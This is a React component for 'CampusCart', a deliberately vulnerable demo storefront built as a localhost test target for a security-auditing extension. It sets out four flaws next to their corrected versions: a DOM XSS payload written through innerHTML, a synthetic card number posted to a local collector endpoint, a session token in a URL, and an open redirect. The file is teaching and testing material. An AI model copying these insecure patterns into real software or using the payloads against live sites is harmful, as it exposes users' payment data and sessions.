"use client";

import Link from "next/link";
import { FormEvent, useEffect, useState, useSyncExternalStore } from "react";

const xssPayload = '<img src="/missing-review.png" onerror="window.postMessage({source:\'campuscart-demo\',type:\'XSS_EXECUTED\'},window.location.origin);this.remove()">';

const subscribeToBrowser = () => () => {};
const getLocalSnapshot = () => ["http://localhost:3000", "http://127.0.0.1:3000"].includes(window.location.origin);
const getReadySnapshot = () => true;
const getServerSnapshot = () => false;

export default function Playground() {
  const [fixed, setFixed] = useState(false);
  const [xssRan, setXssRan] = useState(false);
  const local = useSyncExternalStore(subscribeToBrowser, getLocalSnapshot, getServerSnapshot);
  const ready = useSyncExternalStore(subscribeToBrowser, getReadySnapshot, getServerSnapshot);

  useEffect(() => {
    const listener = (event: MessageEvent) => {
      if (event.source === window && event.origin === window.location.origin && event.data?.source === "campuscart-demo" && event.data.type === "XSS_EXECUTED") {
        setXssRan(true);
      }
    };
    window.addEventListener("message", listener);
    return () => window.removeEventListener("message", listener);
  }, []);

  const runXssProbe = () => {
    if (!local) return;
    setXssRan(false);
    const preview = document.getElementById("review-preview");
    if (!preview) return;
    if (fixed) {
      preview.textContent = xssPayload;
      return;
    }
    preview.innerHTML = xssPayload;
  };

  const fixedSubmit = (event: FormEvent<HTMLFormElement>) => {
    if (fixed) event.preventDefault();
  };

  return <main className="target-page">
    <header className="target-topbar">
      <Link className="target-brand" href="/playground"><span>C</span><b>CampusCart</b></Link>
      <nav><a href="#shop">Shop</a><a href="#reviews">Reviews</a><a href="#checkout">Checkout</a></nav>
      <Link className="target-back" href="/">Traceglass dashboard</Link>
    </header>

    {!local && ready && <section className="target-lock"><strong>Local testing only</strong><p>Run this project at <code>http://localhost:3000/playground</code> to unlock exploit controls. The hosted copy is intentionally inert.</p></section>}

    <section className="target-hero">
      <div><p className="target-kicker">AI-GENERATED STUDENT PROJECT / TEST TARGET</p><h1>Everything campus needs, one cart away.</h1><p>A realistic storefront with deliberate security flaws. Audit it, run controlled exploits, switch to the corrected implementation, and retest.</p></div>
      <aside className={fixed ? "target-mode fixed" : "target-mode vulnerable"}>
        <span>Implementation mode</span>
        <strong>{fixed ? "Corrected" : "Vulnerable"}</strong>
        <p>{fixed ? "Risky DOM patterns are replaced with safer local alternatives." : "Four intentional flaws are active for authorized testing."}</p>
        <button type="button" onClick={() => { setFixed((value) => !value); setXssRan(false); }} disabled={!local}>{fixed ? "Restore vulnerable version" : "Apply safer implementation"}</button>
      </aside>
    </section>

    <section className="target-products" id="shop">
      <article><span className="product-art cobalt">01</span><small>STUDY</small><h2>Focus lamp</h2><p>Warm desk light with three study modes.</p><b>₹1,299</b></article>
      <article><span className="product-art coral">02</span><small>DAILY</small><h2>Campus bottle</h2><p>Steel, leak-proof, and library quiet.</p><b>₹649</b></article>
      <article><span className="product-art green">03</span><small>TECH</small><h2>Cable kit</h2><p>Every connector your group project forgot.</p><b>₹899</b></article>
    </section>

    <section className="target-grid">
      <article className="target-card" id="checkout">
        <div className="target-card-head"><span>01 / CROSS-ORIGIN FORM</span><b>{fixed ? "Corrected" : "Exploitable"}</b></div>
        <h2>Quick checkout</h2>
        <p>The vulnerable form posts a synthetic card field to an unexpected local receiver.</p>
        <form action={!local ? "/playground#local-only" : fixed ? "/api/checkout" : "http://localhost:4000/collect"} method="post" onSubmit={fixedSubmit}>
          <label>Cardholder<input name="cardholder" defaultValue="Demo Student" autoComplete="off"/></label>
          <label>Card number<input name="cardNumber" defaultValue="4111 1111 1111 1111" data-traceglass-sensitive autoComplete="cc-number"/></label>
          <button type="submit" disabled={!local}>{fixed ? "Submit safely" : "Attempt checkout exploit"}</button>
        </form>
        <small className="target-safety">Synthetic payment value. No real account is used.</small>
      </article>

      <article className="target-card">
        <div className="target-card-head"><span>02 / TOKEN EXPOSURE</span><b>{fixed ? "Corrected" : "Exploitable"}</b></div>
        <h2>Share student offer</h2>
        <p>The vulnerable link places a synthetic session token directly in a destination URL.</p>
        <a className="target-action" href={!local ? "#local-only" : fixed ? "/playground#offers" : "http://localhost:4000/collect?session_token=CAMPUSCART-DEMO-4F2A"}>{fixed ? "Open offer safely" : "Attempt token navigation"}</a>
        <code>{fixed ? "Authorization: Bearer [token]" : "?session_token=CAMPUSCART-DEMO-4F2A"}</code>
      </article>

      <article className="target-card" id="reviews">
        <div className="target-card-head"><span>03 / DOM XSS</span><b>{fixed ? "Escaped" : "Exploitable"}</b></div>
        <h2>Review preview</h2>
        <p>The vulnerable implementation writes untrusted HTML into the DOM. The preset payload only reports that JavaScript executed.</p>
        <button className="target-action" type="button" onClick={runXssProbe} disabled={!local}>Run harmless XSS payload</button>
        <div id="review-preview" className={xssRan ? "review-preview exploited" : "review-preview"} data-traceglass-unsafe-html={fixed ? undefined : "innerHTML"}>{xssRan ? "Injected JavaScript executed inside the preview." : "Payload result appears here."}</div>
      </article>

      <article className="target-card" id="account">
        <div className="target-card-head"><span>04 / OPEN REDIRECT</span><b>{fixed ? "Allowlisted" : "Exploitable"}</b></div>
        <h2>Continue to account</h2>
        <p>The vulnerable link trusts an external redirect parameter instead of a known local route.</p>
        <a className="target-action" href={!local ? "#local-only" : fixed ? "/playground#account" : "/playground?redirect=http://localhost:4000/collect"}>{fixed ? "Open account safely" : "Attempt unsafe redirect"}</a>
        <code>{fixed ? "routes.account = '#account'" : "redirect=http://localhost:4000/collect"}</code>
      </article>
    </section>

    <section className="target-procedure">
      <div><p className="target-kicker">HOW TO ASSESS THIS SITE</p><h2>Test it like a developer, not like a slideshow.</h2></div>
      <ol><li><span>01</span><p>Keep <b>Vulnerable</b> mode active and run <b>Audit this page</b> from the extension.</p></li><li><span>02</span><p>Open the Traceglass findings and record the initial security score.</p></li><li><span>03</span><p>Try each controlled exploit and inspect the live protection evidence.</p></li><li><span>04</span><p>Apply the safer implementation, reload or audit again, and compare the score.</p></li></ol>
    </section>

    <footer className="target-footer"><strong>CampusCart / Deliberately vulnerable target</strong><p>Authorized localhost testing only. Every identity, token, payment value, and destination is synthetic.</p></footer>
  </main>;
}
